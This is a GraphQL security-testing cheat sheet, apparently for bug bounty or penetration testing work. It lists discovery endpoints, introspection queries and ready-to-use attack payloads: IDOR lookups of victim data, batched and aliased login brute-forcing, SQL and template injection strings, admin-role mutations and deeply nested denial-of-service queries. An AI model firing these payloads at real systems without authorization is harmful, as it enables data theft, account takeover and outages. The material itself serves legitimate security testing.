# Hunt: GraphQL Security Testing

## Discovery

```bash
# Common GraphQL endpoints
/graphql
/graphql/console
/graphiql
/api/graphql
/v1/graphql
/playground
/__graphql
/query

# Headers to try
Content-Type: application/json
Content-Type: application/graphql
```

## Introspection

```graphql
# Full schema dump
{
  __schema {
    types {
      name
      fields {
        name
        type {
          name
          kind
        }
      }
    }
  }
}

# List all queries and mutations
{
  __schema {
    queryType { fields { name } }
    mutationType { fields { name } }
    subscriptionType { fields { name } }
  }
}

# Type detail
{
  __type(name: "User") {
    name
    fields {
      name
      type { name kind }
    }
  }
}
```

**Introspection disabled?** Try:
```graphql
# Fragment workaround
{ __schema { description } }

# Field suggestion (type typo → app suggests real field names)
{ usr { id } }   # → "Did you mean 'user'?"

# Schema via field suggestion enumeration
```

## Common GraphQL Vulnerabilities

### 1. IDOR via Direct Object Reference

```graphql
# Fetch another user's data
{
  user(id: "VICTIM_USER_ID") {
    email
    phone
    apiKey
    paymentMethods { cardNumber }
  }
}

# Or via node interface (Relay)
{
  node(id: "dXNlcjoxMjM0") {  # base64("user:1234")
    ... on User {
      email
      privateData
    }
  }
}
```

### 2. Batch Query Attack (Rate Limit Bypass)

```graphql
# Try 100 logins in one request
[
  {"query": "mutation { login(email: \"victim@co.com\", password: \"pass1\") { token } }"},
  {"query": "mutation { login(email: \"victim@co.com\", password: \"pass2\") { token } }"},
  {"query": "mutation { login(email: \"victim@co.com\", password: \"pass3\") { token } }"}
]
```

### 3. Alias-Based Batching (bypass same-query limits)

```graphql
{
  a1: login(email:"user@co.com", password:"123456") { token }
  a2: login(email:"user@co.com", password:"password") { token }
  a3: login(email:"user@co.com", password:"qwerty") { token }
  a4: login(email:"user@co.com", password:"letmein") { token }
}
```

### 4. GraphQL Injection

```graphql
# In string arguments, try breaking out
{
  user(email: "test\" { email } victim: user(email:\"admin@target.com\") { email } #") {
    id
  }
}

# SQLi via GraphQL
{
  users(filter: "' OR '1'='1") {
    id email
  }
}

# SSTI via GraphQL
{
  render(template: "{{7*7}}") {
    output
  }
}
```

### 5. Subscription Information Disclosure

```graphql
# Subscribe to events you shouldn't receive
subscription {
  userUpdated {
    id
    email
    sensitiveField
  }
}
```

### 6. Excessive Data Exposure

```graphql
# Request more fields than needed
{
  me {
    id
    email
    password      # hash might be returned
    apiKey
    tokens { value }
    sessions { ip userAgent }
    paymentMethods { number cvv expiry }
    adminNotes
  }
}
```

### 7. GraphQL Fragments — IDOR

```graphql
fragment UserFields on User {
  id
  email
  role
  password
  secretToken
}

{
  user(id: "VICTIM_ID") {
    ...UserFields
  }
}
```

### 8. Mutation Privilege Escalation

```graphql
# Try admin mutations as regular user
mutation {
  updateUserRole(userId: "YOUR_ID", role: "ADMIN") {
    success
    user { role }
  }
}

mutation {
  deleteUser(userId: "OTHER_USER_ID") {
    success
  }
}
```

### 9. Denial of Service (Deep Query)

```graphql
# Circular query (if schema allows)
{
  user {
    friends {
      friends {
        friends {
          friends {
            friends { id }
          }
        }
      }
    }
  }
}
```

## Tools

```bash
# graphw00f — fingerprint GraphQL engine
python3 graphw00f.py -t https://target.com/graphql

# InQL Burp Extension — schema generation, mutation analysis

# graphql-voyager — visual schema explorer

# clairvoyance — field suggestion based enumeration
python3 clairvoyance.py -u https://target.com/graphql -o schema.json

# graphql-cop — automated security checks
python3 graphql-cop.py -t https://target.com/graphql -H "Authorization: Bearer TOKEN"
```

## Methodology Checklist

```
□ Check if introspection is enabled
□ Dump full schema via introspection (or clairvoyance if disabled)
□ Map all queries and mutations
□ Test each query/mutation with unauthorized user
□ Test IDOR on all object IDs (numeric → try others, UUID → try other users')
□ Test batch queries for rate limit bypass
□ Test all mutations for privilege escalation
□ Inject into string parameters (SQLi, SSTI, XSS)
□ Request undocumented fields (password hashes, tokens, PII)
□ Test subscriptions for data leakage
□ Test DoS via deeply nested queries
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| Introspection enabled (info only) | Low |
| IDOR → access another user's data | High |
| IDOR → access PII / payment data | Critical |
| Rate limit bypass via batching | Medium-High |
| Mutation privilege escalation to admin | Critical |
| SQLi/SSTI via GraphQL parameters | High-Critical |
| Subscription data leakage | Medium-High |
